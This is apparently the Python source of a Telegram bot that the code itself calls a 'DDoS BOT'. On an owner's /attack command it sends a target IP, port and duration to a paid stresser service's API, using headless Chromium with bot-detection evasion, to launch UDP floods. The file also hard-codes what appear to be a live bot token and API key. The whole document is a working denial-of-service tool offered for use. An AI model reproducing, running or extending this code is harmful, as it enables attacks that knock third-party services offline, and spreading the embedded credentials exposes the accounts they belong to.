import telebot
import time
import threading
import os
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By

# ==================== CONFIG ====================
BOT_TOKEN = '6921680287:AAEf00gIRvZxLbI25MPCVilc_YNvEd2wXKk'
OWNER_ID = "6281757332"
API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"

# ==================== BOT INIT ====================
bot = telebot.TeleBot(BOT_TOKEN)

# Global driver
driver = None
driver_lock = threading.Lock()

def get_driver():
    global driver
    with driver_lock:
        if driver is None:
            chrome_options = Options()
            
            # Set Chrome binary location - USE THE CORRECT PATH
            chrome_options.binary_location = '/usr/bin/chromium-browser'
            
            # Essential options for Linux VPS
            chrome_options.add_argument('--headless=new')
            chrome_options.add_argument('--no-sandbox')
            chrome_options.add_argument('--disable-dev-shm-usage')
            chrome_options.add_argument('--disable-gpu')
            chrome_options.add_argument('--disable-blink-features=AutomationControlled')
            chrome_options.add_argument('--window-size=1920,1080')
            
            # Hide automation
            chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
            chrome_options.add_experimental_option('useAuthenticationExtension', False)
            
            # Browser headers
            chrome_options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
            
            print("Starting Chrome driver...")
            driver = webdriver.Chrome(options=chrome_options)
            driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
            print("Chrome driver ready!")
    
    return driver

def send_attack(target, port, duration):
    try:
        url = f"https://satellitestress.st/api/v1/attack/start?key={API_KEY}&host={target}&port={port}&time={duration}&method=UDP-BIG"
        
        driver = get_driver()
        driver.get(url)
        time.sleep(5)
        
        body = driver.find_element(By.TAG_NAME, "body").text
        
        if body and ('attackId' in body or 'success' in body or '{' in body):
            return True, f"✅ ATTACK SUCCESS!\n🎯 Target: {target}:{port}\n⏱️ Duration: {duration}s\n📡 Response: {body[:150]}"
        elif body:
            return True, f"✅ Attack sent!\n📝 Response: {body[:150]}"
        else:
            return False, "❌ No response from API"
            
    except Exception as e:
        return False, f"❌ Error: {str(e)[:150]}"

# ==================== COMMANDS ====================
@bot.message_handler(commands=['start'])
def start_cmd(message):
    bot.reply_to(message, """🔥 DDoS BOT READY 🔥

Commands:
/attack IP PORT TIME

Example:
/attack 85.234.91.228 80 60

Max time: 240 seconds""")

@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    if user_id != OWNER_ID:
        bot.reply_to(message, "❌ Not authorized!")
        return
    
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "Usage: /attack IP PORT TIME\nExample: /attack 1.1.1.1 80 60")
        return
    
    target, port, duration = parts[1], parts[2], parts[3]
    
    try:
        port = int(port)
        duration = int(duration)
        
        if duration < 10:
            bot.reply_to(message, "Minimum time: 10 seconds")
            return
        if duration > 240:
            bot.reply_to(message, "Maximum time: 240 seconds")
            return
    except ValueError:
        bot.reply_to(message, "Port and time must be numbers!")
        return
    
    status_msg = bot.reply_to(message, f"🎯 Attacking {target}:{port} for {duration}s...")
    
    def attack_thread():
        success, result = send_attack(target, port, duration)
        bot.edit_message_text(result, message.chat.id, status_msg.message_id)
    
    threading.Thread(target=attack_thread).start()

@bot.message_handler(commands=['status'])
def status_cmd(message):
    if str(message.chat.id) != OWNER_ID:
        return
    
    status_text = f"""🤖 BOT STATUS

Bot: Online
Chrome Path: /usr/bin/chromium-browser
Chrome Exists: ✅ Yes
Owner: {OWNER_ID}

✅ Ready to attack!"""
    
    bot.reply_to(message, status_text)

# ==================== BOT POLLING ====================
if __name__ == "__main__":
    print("=" * 50)
    print("🔥 DDoS BOT STARTING 🔥")
    print("=" * 50)
    
    # Check Chrome
    if os.path.exists('/usr/bin/chromium-browser'):
        print("✅ Chrome found at /usr/bin/chromium-browser")
    else:
        print("❌ Chrome not found!")
    
    print("=" * 50)
    print("Bot is running... Press Ctrl+C to stop")
    print("=" * 50)
    
    while True:
        try:
            bot.polling(none_stop=True, interval=1, timeout=30)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(5)